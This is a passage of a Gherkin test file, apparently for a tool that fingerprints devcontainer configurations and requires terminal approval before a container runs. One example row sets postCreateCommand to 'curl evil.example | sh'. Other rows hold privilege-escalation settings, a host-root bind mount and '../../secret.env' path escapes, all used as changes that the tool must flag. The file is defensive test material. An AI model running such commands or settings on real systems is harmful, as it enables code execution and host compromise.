    Then doctor reports the independently calculated fingerprint and complete effective settings
    And it exits with code 0
    And the approval checkout and host state are unchanged

    Examples:
      | controls      | field        |
      | C1            | containerEnv |
      | bidirectional | containerEnv |
      | C1            | name         |
      | bidirectional | name         |

  @slice-26 @ID-APPROVAL-59 @local-engine-fixture
  Scenario Outline: A network grant requires both review terminals and plain output
    Given an approval checkout and isolated host state
    And the checkout requests the allowlist "api.example.com"
    When approve runs at a terminal in "<mode>" with streams "<streams>"
    Then it reports approval problem "approve.confirmation-required" with exit 1
    And its guidance names "itos container approve" and "terminal"
    And it never prompts or records approval
    And the approval checkout and host state are unchanged

    Examples:
      | mode                  | streams                           |
      | plain                 | redirected stdin and stdout       |
      | plain                 | terminal stdin, redirected stdout |
      | plain                 | redirected stdin, terminal stdout |
      | --json                | terminal stdin and stdout         |
      | inherited ITOS_JSON=1 | terminal stdin and stdout         |

  # Slice-111: the approval accepts every devcontainer.json key and feature. The person's call
  # (decisions.md:436, 2026-12-04): every devcontainer feature is supported, the one guard is the
  # approval of the merged configuration's fingerprint, and what the person approved at a terminal
  # is accepted, privileged included. No guard is added, so no threat model: this removes the
  # manifest check's key allowlist and keeps the approval.
  #
  # What changes in the manifest check (doctor, approve and run share it). Every key of the file is
  # accepted, whatever its value, and so is a features object of any options (run too: slice-98's
  # `Features: command == doctor || approve` goes). Named containerUser and remoteUser are accepted
  # (manifest.identity and approval.identity.mismatch go): the run already runs as the approved
  # uid:gid whatever the file names. What stays is the check of the keys the product itself reads:
  # a readable, parseable, duplicate-free file; an `image` that is a pinned reference (the approval
  # binds that image's ID, looked up before the CLI builds anything); `name` a string; the
  # `workspaceFolder` rule (/workspace or an existing real subdirectory); the `containerEnv` rules
  # (strings, reserved names, no `${`); and no `${` in name, image or workspaceFolder. Other keys may
  # hold `${localEnv:NAME}` and the like: the CLI resolves them at the run with the environment the
  # run gives it, DOCKER_HOST, HOME and PATH alone, and the approval shows them unresolved.
  # Nothing about the image's own devcontainer.metadata label changes (manifest.metadata stays);
  # that check is a separate list, left for the manager to rule on.
  #
  # Three keys stay refused, as manifest.unsupported at the key: build, dockerFile and
  # dockerComposeFile. Measured with the CLI 0.86.0 (`devcontainer up` with "image" and a "build"
  # object): the CLI builds from the Dockerfile and ignores the image, so what runs is an image the
  # approval never looked up, built from files it does not fingerprint. Accepting them needs an
  # approval that binds a build, which is its own item. This is the one contradiction of "every key"
  # and it names a measured fact, not an attacker.
  #
  # How the snapshot holds the whole configuration. The record's manifest member gains
  # `configuration`: the file's whole content, comments and trailing commas removed, as canonical
  # JSON with every number kept as its literal text (the same rule as devcontainer.configuration).
  # It is bound by the fingerprint, shown in the review's effective settings, and a change to any
  # key of it is a difference at /manifest/configuration/<key>. The merged configuration cannot
  # stand in for it: the CLI re-merges what features and image metadata contribute at every up, so a
  # generated file built from the merged one would double every mount and securityOpt. A record
  # written before this member has none and compares as changed at /manifest/configuration, as
  # slice-97's records did at /devcontainer.
  #
  # Files the configuration names by path. Measured with the CLI 0.86.0: with --config pointing
  # outside the checkout's .devcontainer folder it refuses a local feature ("Resolved path must be a
  # child of the .devcontainer/ folder"), and with --config in the checkout it reads the local
  # feature from the checkout at up whatever the override says. So a local feature cannot be copied
  # out of the checkout and is read from it at up. The approval already fingerprints each local
  # feature folder (slice-97, devcontainer.features), and run's own readiness reads the CLI and
  # compares that fingerprint immediately before the generated file is built, so a changed folder is
  # approval "changed" before up. The window between that comparison and the CLI's read stays open,
  # as it does for the project's file today before slice-98; it is accepted for now.

  @slice-111 @ID-APPROVAL-89 @local-engine-fixture
  Scenario Outline: Approve accepts a configuration with keys the restricted profile refused and shows them in the review
    Given an approval checkout and isolated host state
    And the checkout's devcontainer.json also sets "<keys>"
    When bare approve runs at a terminal and receives "y" after the review
    Then the terminal review's effective settings hold "<shown>" under "manifest" and "configuration"
    And it exits with code 0
    And the sole active approval is the exact candidate at generation "1" in protected host state
    And the approved record's manifest configuration holds every key the file holds

    Examples:
      | keys                                                                      | shown                                      |
      | "privileged": true                                                        | "privileged":true                          |
      | "runArgs": ["--cap-add=NET_ADMIN"]                                        | "runArgs":["--cap-add=NET_ADMIN"]          |
      | "mounts": ["type=bind,source=/srv/data,target=/data"]                      | "mounts":["type=bind,source=/srv/data,target=/data"] |
      | "capAdd": ["SYS_PTRACE"], "securityOpt": ["seccomp=unconfined"]            | "capAdd":["SYS_PTRACE"]                    |
      | "postCreateCommand": "npm ci", "initializeCommand": "echo host"            | "initializeCommand":"echo host"            |
      | "features": {"./local-tool": {"flag": true}}                              | "features":{"./local-tool":{"flag":true}}  |
      | "remoteUser": "vscode", "containerUser": "node"                            | "remoteUser":"vscode"                      |
      | "forwardPorts": [3000], "hostRequirements": {"cpus": 2}, "init": true      | "forwardPorts":[3000]                      |
      | "customizations": {"anyEditor": {"settings": {"a": 1}}}                   | "customizations":{"anyEditor"              |
      | "x-worker": {}, "$schema": "https://example.invalid/schema.json"           | "x-worker":{}                              |

  # Doctor and run take the same check, so a file approve accepts is not refused by either.
  @slice-111 @ID-APPROVAL-90 @local-engine-fixture
  Scenario Outline: Doctor and run accept the same keys approve does
    Given an approval checkout and isolated host state
    And the checkout's devcontainer.json also sets "<keys>"
    When itos-container runs with "<command>"
    Then its JSON output does not report "manifest.unsupported" or "manifest.identity"

    Examples:
      | keys                                                  | command                          |
      | "privileged": true, "runArgs": ["--init"]              | doctor --manifest-only --json    |
      | "features": {}, "postCreateCommand": "true"            | doctor --json                    |
      | "remoteUser": "vscode", "mounts": ["type=volume,target=/v"] | run --json -- true          |

  # build, dockerFile and dockerComposeFile stay refused as manifest.unsupported at the key. The
  # existing refusal scenarios of manifest.feature (ID-MANIFEST-07's build, dockerFile and
  # dockerComposeFile rows, and ID-MANIFEST-17's neighbours) stay live and are the cover; the fix
  # removes only the other rows.

  # Any change of any key of the file, one the merged configuration may not show (runArgs is not in
  # an image's metadata), is a difference the run stops for. The unchanged-from-record case stays
  # matching.
  @slice-111 @ID-APPROVAL-92 @local-engine-fixture
  Scenario Outline: A changed key of the file needs a new approval at that key
    Given an approval checkout and isolated host state
    And the checkout's devcontainer.json also sets "<before>"
    And a seeded matching approval at generation "1"
    When the checkout's devcontainer.json is changed to also set "<after>"
    And itos-container runs with "run -- true"
    Then run refuses approval "changed" with exit 77 and names "itos container approve"
    And its error output says "run approval changed at <path>;"
    And the devcontainer CLI was never called as "up" or "exec"

    Examples:
      | before                                 | after                                              | path                               |
      | "runArgs": ["--init"]                  | "runArgs": ["--init", "--privileged"]               | /manifest/configuration/runArgs    |
      | "postCreateCommand": "true"            | "postCreateCommand": "curl evil.example \| sh"      | /manifest/configuration/postCreateCommand |
      | "remoteUser": "vscode"                 | "remoteUser": "root"                               | /manifest/configuration/remoteUser |
      | "mounts": []                           | "mounts": ["type=bind,source=/,target=/host"]       | /manifest/configuration/mounts     |

  # The identity guard is gone: a named user is not a mismatch with the effective UID, because the
  # run's user is the approved uid:gid, recorded in the manifest member as before.
  @slice-111 @ID-APPROVAL-93 @local-engine-fixture
  Scenario Outline: A named user in the configuration is not a mismatch with the effective UID
    Given an approval checkout and isolated host state
    And the checkout's devcontainer.json also sets "<keys>"
    When bare approve runs at a terminal and receives "y" after the review
    Then the sole active approval is the exact candidate at generation "1" in protected host state
    And the approved record's manifest containerUser and remoteUser are the effective UID
    And it exits with code 0

    Examples:
      | keys                                              |
      | "remoteUser": "vscode"                            |
      | "containerUser": "node"                           |
      | "remoteUser": "0", "containerUser": "root"         |
      | "remoteUser": "../../etc", "containerUser": "a,b" |

  # Old scenarios this item supersedes (the fix commit removes or rewrites each and names, in its
  # body, the new scenario that covers the behaviour; the fix finds any other by running the
  # features that call the manifest check):
  #   manifest.feature: ID-MANIFEST-07 (refuse unsupported execution and permission fields) keeps
  #     only its build, dockerFile and dockerComposeFile rows, the live refusal scenarios stay as their cover; the other
  #     rows are accepted keys, covered by ID-APPROVAL-89, ID-APPROVAL-90 and ID-RUN-36. ID-MANIFEST-17
  #     (every lifecycle hook) and the manifest.unsupported rows at lines 637 and 777, ID-MANIFEST-22's
  #     privileged and remoteUser rows, ID-MANIFEST-25's customizations rows and ID-MANIFEST-23's
  #     initializeCommand row go the same way; the remaining checks of those scenarios (value,
  #     reserved, duplicate, syntax) keep their rows.
  #   approval.feature: ID-APPROVAL-27 and ID-APPROVAL-55 swap their initializeCommand defect for a
  #     build defect (same rule, manifest.unsupported); the identity-mismatch scenario at line 301
  #     is covered by ID-APPROVAL-93 and goes.
  #   doctor.feature: ID-DOCTOR rows at lines 776, 780 and 781 (approval.identity.mismatch) go with
  #     it, covered by ID-APPROVAL-93.
  #   run.feature: the initializeCommand row becomes a build row; the two identity.mismatch rows go,
  #     covered by ID-APPROVAL-93.
  # The device-and-inode and image-label rules (manifest.metadata) are not touched.

  # Slice-111, after review.
  #
  # Local features are used from a private copy. Measured with the CLI 0.86.0: it accepts a local
  # feature only when its folder is a child of <--workspace-folder>/.devcontainer, whatever --config
  # says, and it reads the folder from there at up. So a run whose approval holds a local feature
  # (a devcontainer.features entry of type file-path) copies each approved feature folder into the
  # run's private directory under a folder named .devcontainer, at the path the approval gives
  # relative to the configuration's folder, keeping links as links as the approval's digest does. The run
  # checks that each copy's digest equals the approved one before it calls the CLI; a copy that
  # differs, because the folder changed after the readiness compare, is approval "changed" at
  # /devcontainer/features with exit 77 and no CLI call after the read. It then gives the CLI
  # --workspace-folder <run directory>, --config <run directory>/.devcontainer/devcontainer.json
  # (the approved configuration, written there) and --override-config as before. The checkout still
  # reaches the container, bound at /workspace by the generated workspaceMount, so what the CLI's
  # workspace folder is does not change where the command works. The one visible difference is
  # ${localWorkspaceFolder} and ${localWorkspaceFolderBasename}: with the run directory as the
  # workspace folder the CLI would resolve them to it, so the run replaces both, in the generated
  # configuration only, with the approved checkout's root and base name. A run whose approval holds
  # no local feature is unchanged: --workspace-folder and --config are the checkout's, as in slice-98.
  # The window the first spec accepted is closed: a feature swapped after the compare cannot add a
  # mount, capAdd or privileged through its devcontainer-feature.json, because the copy was
  # digested after the swap or the swap came after the copy was made.
  #
  # The image's devcontainer.metadata label. Its check was part of the same key allowlist and goes
  # the same way: the merged configuration the approval fingerprints already includes the label's
  # entries, so a named user, a hook, a mount or any key in it is accepted and is shown by the
  # review as part of devcontainer.configuration. What stays is that the label is read at all: text
  # over 64 KiB, not strict JSON, or not an array of objects is still manifest.metadata, since the
  # CLI could not read it either.
  #
  # The review shows a host command. initializeCommand runs on the host at up, through the CLI with
  # its fixed environment, so the review prints it on a line of its own before the question,
  # "runs on the host before the container starts: initializeCommand <text>", with the exact text of
  # each command (a string, or each word of an array or object form). It reads the merged
  # configuration, so one that an image label or a feature contributes is shown too.

  @slice-111 @ID-APPROVAL-94 @local-engine-fixture
  Scenario Outline: An image label's hooks, named user and mounts are accepted and shown at approval
    Given an approval checkout and isolated host state
    And the cached image's devcontainer.metadata label is <label>
    When bare approve runs at a terminal and receives "y" after the review
    Then the terminal review's effective settings hold "<shown>" under "devcontainer" and "configuration"
    And it exits with code 0
    And the sole active approval is the exact candidate at generation "1" in protected host state

    Examples:
      | label                                                                                      | shown                          |
      | [{"remoteUser":"vscode"}]                                                                  | "remoteUser":"vscode"          |
      | [{"postCreateCommand":"npm ci","mounts":["type=volume,target=/cache"]}]                    | "postCreateCommand":"npm ci"   |
      | [{"privileged":true,"capAdd":["SYS_PTRACE"],"customizations":{"anyEditor":{}}}]            | "capAdd":["SYS_PTRACE"]        |

  @slice-111 @ID-APPROVAL-96 @local-engine-fixture
  Scenario Outline: The review shows a host command's exact text before the question
    Given an approval checkout and isolated host state
    And the <source> sets "initializeCommand" to <command>
    When bare approve runs at a terminal and receives "y" after the review
    Then the review printed the whole line "runs on the host before the container starts: initializeCommand <text>" before "Approve these settings? y/N: "
    And it exits with code 0

    Examples:
      | source                    | command                         | text                    |
      | checkout's devcontainer.json | "touch /tmp/host-marker"     | touch /tmp/host-marker  |
      | checkout's devcontainer.json | ["echo", "two words"]         | echo two words          |
      | cached image's label      | "make host-setup"               | make host-setup         |

  # The restriction line states only what the product's layer holds whatever the file says: the
  # checkout at /workspace, the approved user and group, read-only root, dropped capabilities,
  # no-new-privileges, network none, tmpfs and the pids limit. It makes no claim of a
  # checkout-only host mount, of no ports or of no hooks, which an accepted file can contradict;
  # the configuration shown above it carries the specifics.
  @slice-111 @ID-APPROVAL-97 @local-engine-fixture
  Scenario Outline: The review's restriction line claims only what the product's layer holds
    Given an approval checkout and isolated host state
    And the checkout's devcontainer.json also sets "<keys>"
    When bare approve runs at a terminal and receives "y" after the review
    Then the review printed the whole line "offline-v1: checkout mounted at /workspace; UID:GID override; no supplementary groups; read-only root; dropped capabilities; no-new-privileges; network none; no credential grants; ephemeral tmpfs; pids limit 4096" before "Approve these settings? y/N: "
    And the review before its question does not say "checkout-only", "no ports" or "hooks"
    And it exits with code 0

    Examples:
      | keys                                              |
      | "postCreateCommand": "npm ci"                     |
      | "mounts": ["type=bind,source=/etc,target=/host"]  |
      | "appPort": [3000], "forwardPorts": [3000]         |

  # Measured on a real host (privileged, capAdd and runArgs --cap-add and --privileged each run
  # with Privileged or CapAdd set in the container's HostConfig beside CapDrop ALL, and privileged
  # also with label=disable). "dropped capabilities" is claimed only when the approved
  # configuration adds none: no privileged true, no capAdd entry, no --privileged or --cap-add in
  # runArgs. Otherwise the line says what the file adds, and the configuration above carries the
  # specifics. No refusal and no change to what runs.
  @slice-111 @ID-APPROVAL-98 @local-engine-fixture
  Scenario Outline: The restriction line does not claim dropped capabilities the file adds back
    Given an approval checkout and isolated host state
    And the checkout's devcontainer.json also sets "<keys>"
    When bare approve runs at a terminal and receives "y" after the review
    Then the review printed the whole line "offline-v1: checkout mounted at /workspace; UID:GID override; no supplementary groups; read-only root; capabilities added by the file (<adds>); no-new-privileges; network none; no credential grants; ephemeral tmpfs; pids limit 4096" before "Approve these settings? y/N: "
    And the review before its question does not say "dropped capabilities"
    And it exits with code 0

    Examples:
      | keys                                         | adds       |
      | "privileged": true                           | privileged |
      | "capAdd": ["SYS_ADMIN"]                      | capAdd     |
      | "runArgs": ["--privileged"]                  | runArgs    |
      | "runArgs": ["--cap-add=ALL"]                 | runArgs    |
      | "privileged": true, "capAdd": ["NET_ADMIN"]  | privileged, capAdd |

  # Review finding: what an image label or a feature adds reaches the approval only through the
  # merged configuration. The line reads those settings as well as the file's own.
  @slice-111 @ID-APPROVAL-100 @local-engine-fixture
  Scenario Outline: The restriction line does not claim dropped capabilities that the merged configuration adds back
    Given an approval checkout and isolated host state
    And the devcontainer CLI merges "<member>" as <value>
    When bare approve runs at a terminal and receives "y" after the review
    Then the review printed the whole line "offline-v1: checkout mounted at /workspace; UID:GID override; no supplementary groups; read-only root; capabilities added by the file (<adds>); no-new-privileges; network none; no credential grants; ephemeral tmpfs; pids limit 4096" before "Approve these settings? y/N: "
    And the review before its question does not say "dropped capabilities"
    And it exits with code 0

    Examples:
      | member     | value                 | adds       |
      | privileged | true                  | privileged |
      | capAdd     | ["NET_ADMIN"]         | capAdd     |
      | runArgs    | ["--cap-add=ALL"]     | runArgs    |

  # The owner approved (2026-12-09): a link in a local feature folder is kept as a link and never
  # followed, in the approval's folder digest and in the run's copy. Threat model: the attacker is a
  # hostile workload that controls the checkout between runs. It puts a link in the feature folder
  # to a host file the person can read, such as a private key, and the digest or the copy would
  # read that file and carry its bytes into the image. The guard stops that read-through, and a
  # feature that links to a file inside its own folder keeps working. Accepted: the digest records
  # a link's target text and no more, so a link to a checkout file is not covered by that file's
  # bytes. The folder itself, as the CLI names it, is still resolved.
  # Slice-111 after review: the digest of a folder whose link is kept as a link is the canonical entry
  # {path, type "link", mode "0777", sha256 null, target the link's text}, sorted among the others.
  @slice-111 @ID-APPROVAL-102 @local-engine-fixture
  Scenario Outline: A link in a local feature folder is digested as a link and what it points to is never read
    Given an approval checkout and isolated host state
    And the checkout holds the local feature folder ".devcontainer/local-tool"
    And the local feature folder <defect>
    When itos-container runs with "doctor --json"
    Then it exits with code 0
    And doctor reports one file-path feature "./local-tool" whose digest keeps each link as a link

    Examples:
      | defect                                                                       |
      | holds a link to a file outside the checkout that its owner cannot read       |
      | holds a dangling link                                                        |
      | holds a link to its own parent directory                                     |

  @slice-111 @ID-APPROVAL-103 @local-engine-fixture
  Scenario: A change to the bytes a local feature's link points to is not a change to the feature
    Given an approval checkout and isolated host state
    And the checkout holds the local feature folder ".devcontainer/local-tool"
    And a seeded matching approval at generation "1"
    When doctor inspects before and after the devcontainer change "rewrite the bytes of the checkout file the folder's link points to"
    Then both inspections report matching approval and identical independently calculated fingerprints
    And the active approval bytes and generation are unchanged
  # Also superseded by the image-label change: the "hidden image label requests a user" rows of
  # ID-APPROVAL-27, ID-APPROVAL-55, ID-RUN-09's preflight table and the ID-MANIFEST rows whose label
  # holds a key other than name and customizations; the existing label scenarios keep an unreadable label refused, and ID-APPROVAL-94 covers what is accepted.
  # The initializeCommand rows noted above swap to a build defect, not to a host-command one.
  # What else the CLI derives from --workspace-folder, measured with 0.86.0 on a run that used the
  # private directory: the name of the derived features image ("vsc-<base name of the folder>-<hash
  # of its path>-features", so a run with a local feature leaves one more image tag in the engine
  # than a run with the checkout as the folder; the layers are shared and the label cleanup does not
  # remove tags, left for a later item), and the ${localWorkspaceFolder} variables above. The
  # container's labels hold only the run's own label and devcontainer.metadata, the container name
  # is the engine's, and the workspace mount and folder are the generated file's. So nothing the
  # person approved depends on it: the approval still names the checkout (its checkout member, the
  # fingerprint and the bind at /workspace), and the run directory appears in no approved value.

  # A stable copy, after review (replaces "a copy in the run's private directory" above). A copy
  # made in each run's own directory would make the CLI derive a new features image name per run
  # (vsc-<folder base name>-<hash of the folder path>-features) and leave a tag in the engine every
  # time. So the copy lives at <control state>/features/<sha-256 of the approved settings, 64 hex
  # digits>/, with the configuration at .devcontainer/devcontainer.json and each approved local
  # feature folder at its relative place below .devcontainer. The name is the approval's, so the
  # CLI's image name is the same for every run of one approval and the image is reused. Each run
  # checks the copy before using it: every feature folder in it must have the approved digest and
  # the configuration the approved bytes. A copy that is absent or fails is rebuilt from the checkout
  # into a temporary folder, checked against the approved digests, and renamed into place; a folder
  # that does not match is approval "changed" as above. A run that finds a good copy does not read
  # the checkout's feature folders at all. The control state is outside the checkout and is not
  # mounted, so the workload cannot reach the copy. The copy is kept after the run; removing it is a
  # later item.

  # The person, 2026-12-09: an approval that holds a devcontainer configuration is approved by the
  # person at a terminal, as one with a network allowlist or credentials is. The configuration can
  # hold initializeCommand, privileged, capAdd or host mounts, so no --fingerprint option consents
  # to it, whatever its value; the refusal precedes the format and mismatch checks. A caller with no
  # terminal gets the needs-approval exit from run, and the person approves at a terminal.
  @slice-111 @ID-APPROVAL-104 @local-engine-fixture
  Scenario Outline: The optional exact fingerprint refuses an approval that holds a devcontainer configuration without a terminal
    Given an approval checkout and isolated host state
    And approval state is "<state>"
    When approve runs without a terminal with the independently calculated exact fingerprint and "<mode>"
    Then it reports approval problem "approve.terminal-required" with exit 1
    And its guidance names "itos container approve" and "terminal"
    And it never prompts or records approval
    And the approval checkout and host state are unchanged
    And no engine mutation or image acquisition was attempted

    Examples:
      | state    | mode                       |
      | missing  | plain                      |
      | missing  | --json                     |
      | missing  | inherited ITOS_JSON=1      |
      | missing  | ITOS_JSON=1 with --no-json |
      | matching | --json                     |

  @slice-111 @ID-APPROVAL-105 @local-engine-fixture
  Scenario Outline: No fingerprint option can consent to an approval that holds a devcontainer configuration
    Given an approval checkout and isolated host state
    And the devcontainer CLI merges "privileged" as true
    When approve runs without a terminal with fingerprint "<fingerprint>" as JSON
    Then it reports approval problem "approve.terminal-required" with exit 1
    And its guidance names "itos container approve" and "terminal"
    And no approval record or frozen input is produced
    And the approval checkout and host state are unchanged

    Examples:
      | fingerprint                                |
      | a SHA-256 fingerprint for another checkout |
      | uppercase hexadecimal                      |
      | a bare hexadecimal digest without sha256:  |
      | an empty flag value                        |
      | a short digest                             |

  # Host files that a run argument hands the engine (#181): --env-file is read by the
  # engine from the host, so a hostile clone must not point it at another file without a new yes. Its
  # value is one whole path to the end of its field, joined by "=" or as the next argument, spaces,
  # parentheses and ".." included, so one that leaves the clone stays as written and the clones differ.
  # Red first: today the root is replaced up to the first space and the clones share a fingerprint.
  @slice-102 @ID-APPROVAL-134 @local-engine-fixture
  Scenario Outline: A run argument's env file is one whole path to the end of its field
    Given two clones "main/project" and "clone/project" of the approval checkout in isolated host state
    And the devcontainer CLI merges "runArgs" as ["--env-file={root}/ok.env"] of each clone, where {root} is that clone's own checkout root
    And a seeded matching approval for the main clone
    When doctor inspects the main clone and the clone with "doctor --project {main} --json" after the edit "write the runArgs <arguments> in both clones" to the clone alone
    Then the two fingerprints differ only at "/devcontainer/configuration/runArgs"
    And the clone's approval status named by "--project {main}" is "changed"

    Examples:
      | arguments                                                    |
      | ["--env-file={root}/a b/../../secret.env"]                   |
      | ["--env-file","{root}/a b/../../secret.env"]                 |
      | ["--env-file={root}/a (b)/../../secret.env"]                 |
      | ["--env-file","{root}/a (b)/../../secret.env"]               |

  # The env file is bound by where it really is: one below the clone is shared by every clone, a link
  # to another file makes the approval read changed, and the location is the resolved one.
  @slice-102 @ID-APPROVAL-135 @local-engine-fixture
  Scenario Outline: A link from an env file to another place asks for a new approval
    Given two clones "main/project" and "clone/project" of the approval checkout in isolated host state
    And each clone's devcontainer.json and merged configuration hold "runArgs" as <arguments>, where ${localWorkspaceFolder} is that clone's own checkout root
    And in each clone shared is a link to <first>
    And the person approves the main clone at a terminal
    When doctor inspects the main clone and the clone with "doctor --project {main} --json"
    Then both inspections report the same fingerprint
    And the clone's approval status named by "--project {main}" is "matching"
    When doctor inspects the main clone and the clone with "doctor --project {main} --json" after the edit "make shared a link to <second>" to the clone alone
    Then the two fingerprints differ only at "/devcontainer/envFiles"
    And the clone's approval status named by "--project {main}" is "changed"

    Examples:
      | arguments                                          | first                | second               |
      | ["--env-file=${localWorkspaceFolder}/shared"]      | "{host}/one"         | "{host}/two"         |
      | ["--env-file","${localWorkspaceFolder}/shared"]    | "{host}/one"         | "{host}/two"         |
      | ["--env-file=${localWorkspaceFolder}/shared"]      | "src/lib"            | "src/other"          |
      | ["--env-file","${localWorkspaceFolder}/shared"]    | "gone/one"           | "gone/two"           |

  # A run gives the engine the approved place of the env file, as it does for a mount, however the
  # file spells its path, and leaves the other arguments as written.
  @slice-102 @ID-APPROVAL-136 @local-engine-fixture
  Scenario Outline: A run gives the engine the approved place of an env file
    Given two clones "main/project" and "clone/project" of the approval checkout in isolated host state
    And a local Engine API fixture that lists and removes containers by label
    And each clone's devcontainer.json and merged configuration hold "runArgs" as <arguments>, where ${localWorkspaceFolder} is that clone's own checkout root
    And in each clone shared is a link to <link>
    And the person approves the main clone at a terminal
    When itos-container runs in the clone with "run --project {main} -- true"
    Then it exits with code 0
    And the generated runArgs hold <generated>

    Examples:
      | arguments                                                         | link                                    | generated                                                |
      | ["--env-file=${localWorkspaceFolder}/shared","--rm"]              | "src/lib"                               | "--env-file={the folder shared links to}" then "--rm"    |
      | ["--env-file","${localWorkspaceFolder}/shared"]                   | "src/lib"                               | "--env-file" then "{the folder shared links to}"         |
      | ["--env-file=${localWorkspaceFolder}/src/../shared"]              | "src/lib"                               | "--env-file={the folder shared links to}"                |
      | ["--env-file=${localWorkspaceFolder}/shared"]                     | a host folder named "slice-102-host one" | "--env-file={the folder shared links to}"                |
      | ["--env-file","${localWorkspaceFolder}/shared"]                   | a host folder named "slice-102-host:one" | "--env-file" then "{the folder shared links to}"         |

  # A volume whose approved place holds a colon is mounted through the equivalent mount (125), which
  # has no spelling for the SELinux labels z and Z, and the volume itself cannot name the place. The
  # run refuses it before the engine is called and says how to go on.
  @slice-102 @ID-APPROVAL-137 @local-engine-fixture
  Scenario Outline: A volume with an SELinux label whose approved place holds a colon is refused
    Given two clones "main/project" and "clone/project" of the approval checkout in isolated host state
    And a local Engine API fixture that lists and removes containers by label
    And each clone's devcontainer.json holds the runArg "--volume=${localWorkspaceFolder}/shared:/opt/shared<options>"
    And a seeded matching approval for the main clone
    When in the clone shared is made a link to a host folder whose name holds a colon
    And approve runs at a terminal in the clone with "approve --project {main}" and receives "y" after the review
    And itos-container runs in the clone with "run --project {main} -- true"
    Then it exits with code 2
    And its error output says "run.invalid"
    And its error output says "rename the folder or drop the option"
    And the devcontainer CLI was never called as "up" or "exec" after the link was made

    Examples:
      | options       |
      | :z            |
      | :Z            |
      | :ro,z         |
      | :rshared,Z    |

  # An absolute env file is bound by where it really lies too, whatever the checkout holds: a link on
  # the host that leads to another file asks again.
  @slice-102 @ID-APPROVAL-138 @local-engine-fixture
  Scenario Outline: An env file outside the checkout that is a link is bound by where it leads
    Given two clones "main/project" and "clone/project" of the approval checkout in isolated host state
    And each clone's devcontainer.json and merged configuration bind "runArgs: --env-file={host}/link.env", where {root} is that clone's own checkout root
    And the host file "link.env" is a link to <first>
    And the person approves the main clone at a terminal
    When doctor inspects the main clone and the clone with "doctor --project {main} --json"
    Then both inspections report the same fingerprint
    And the clone's approval status named by "--project {main}" is "matching"
    When doctor inspects the main clone and the clone with "doctor --project {main} --json" after the edit "make the host file "link.env" a link to <second>" to the clone alone
    Then the clone's approval status named by "--project {main}" is "changed"

    Examples:
      | first             | second            |
      | "{host}/one.env"  | "{host}/two.env"  |
      | "{host}/three.env" | "{host}/two.env"  |

  # The engine opens an env file as the kernel does, so ".." after a link leaves the folder the link leads
  # to, while a mount's source is cleaned first: "shared/../config" and "config" are two files that
  # the run gives their own places, and a mount of "config" takes neither's.
  @slice-102 @ID-APPROVAL-139 @local-engine-fixture
  Scenario: Two spellings of one env file are two files, and a mount of the same name is another
    Given two clones "main/project" and "clone/project" of the approval checkout in isolated host state
    And a local Engine API fixture that lists and removes containers by label
    And each clone's devcontainer.json and merged configuration hold "runArgs" as ["--env-file=${localWorkspaceFolder}/shared/../config","--env-file=${localWorkspaceFolder}/config"], where ${localWorkspaceFolder} is that clone's own checkout root
    And each clone's devcontainer.json and merged configuration hold "mounts" as ["type=bind,source=${localWorkspaceFolder}/config,target=/opt/config"], where ${localWorkspaceFolder} is that clone's own checkout root
    And in each clone shared is a link to a host folder named "slice-102-host/sub"
    And the person approves the main clone at a terminal
    When itos-container runs in the clone with "run --project {main} -- true"
    Then it exits with code 0
    And the generated runArgs hold "--env-file={host}/config" then "--env-file=${localWorkspaceFolder}/config"
    And the generated mounts hold "type=bind,source=${localWorkspaceFolder}/config,target=/opt/config"

  # The other host files and places a run argument hands the engine or the docker client (#181), bound
  # as --env-file is. --label-file and the profile file of --security-opt seccomp=PATH or seccomp:PATH
  # are read by the docker client; the values seccomp=unconfined and seccomp=builtin, and the other
  # security options, name no file. The output file --cidfile is no input and is left out. Each
  # value is one whole path to the end of its field, joined by "=" or as the next argument, so one that
  # leaves the clone stays as written and the clones differ.
  @slice-102 @ID-APPROVAL-140 @local-engine-fixture
  Scenario Outline: A run argument's own host file is one whole path to the end of its field
    Given two clones "main/project" and "clone/project" of the approval checkout in isolated host state
    And the devcontainer CLI merges "runArgs" as ["<first>"] of each clone, where {root} is that clone's own checkout root
    And a seeded matching approval for the main clone
    When doctor inspects the main clone and the clone with "doctor --project {main} --json" after the edit "write the runArgs <arguments> in both clones" to the clone alone
    Then the two fingerprints differ only at "/devcontainer/configuration/runArgs"
    And the clone's approval status named by "--project {main}" is "changed"

    Examples:
      | first                                 | arguments                                                     |
      | --label-file={root}/ok.x              | ["--label-file={root}/a b/../../secret.x"]                    |
      | --label-file={root}/ok.x              | ["--label-file","{root}/a (b)/../../secret.x"]                |
      | --security-opt=seccomp={root}/ok.x    | ["--security-opt=seccomp={root}/a b/../../secret.x"]          |
      | --security-opt=seccomp={root}/ok.x    | ["--security-opt","seccomp={root}/a (b)/../../secret.x"]      |
      | --security-opt=seccomp:{root}/ok.x    | ["--security-opt=seccomp:{root}/a b/../../secret.x"]          |
      | --security-opt=seccomp:{root}/ok.x    | ["--security-opt","seccomp:{root}/a (b)/../../secret.x"]      |

  # These files are bound by where they really are, as an env file is (135, 138): one below the clone is
  # shared by every clone, a link to another file, inside the checkout or on the host, makes the
  # approval read changed, and the difference is only the place that file leads to.
  @slice-102 @ID-APPROVAL-141 @local-engine-fixture
  Scenario Outline: A link from a host file of a run argument to another place asks for a new approval
    Given two clones "main/project" and "clone/project" of the approval checkout in isolated host state
    And each clone's devcontainer.json and merged configuration hold "runArgs" as <arguments>, where ${localWorkspaceFolder} is that clone's own checkout root
    And in each clone shared is a link to <first>
    And the person approves the main clone at a terminal
    When doctor inspects the main clone and the clone with "doctor --project {main} --json"
    Then both inspections report the same fingerprint
    And the clone's approval status named by "--project {main}" is "matching"
    When doctor inspects the main clone and the clone with "doctor --project {main} --json" after the edit "make shared a link to <second>" to the clone alone
    Then the two fingerprints differ only at "/devcontainer/envFiles"
    And the clone's approval status named by "--project {main}" is "changed"

    Examples:
      | arguments                                                    | first        | second       |
      | ["--label-file=${localWorkspaceFolder}/shared"]              | "{host}/one" | "{host}/two" |
      | ["--label-file","${localWorkspaceFolder}/shared"]            | "src/lib"    | "src/other"  |
      | ["--security-opt=seccomp=${localWorkspaceFolder}/shared"]    | "{host}/one" | "{host}/two" |
      | ["--security-opt","seccomp=${localWorkspaceFolder}/shared"]  | "src/lib"    | "src/other"  |
      | ["--security-opt=seccomp:${localWorkspaceFolder}/shared"]    | "{host}/one" | "{host}/two" |
      | ["--security-opt","seccomp:${localWorkspaceFolder}/shared"]  | "gone/one"   | "gone/two"   |

  # A run gives the docker client the approved place, whichever way the value is spelled, and leaves the
  # other arguments and the values that name no file as written.
  @slice-102 @ID-APPROVAL-142 @local-engine-fixture
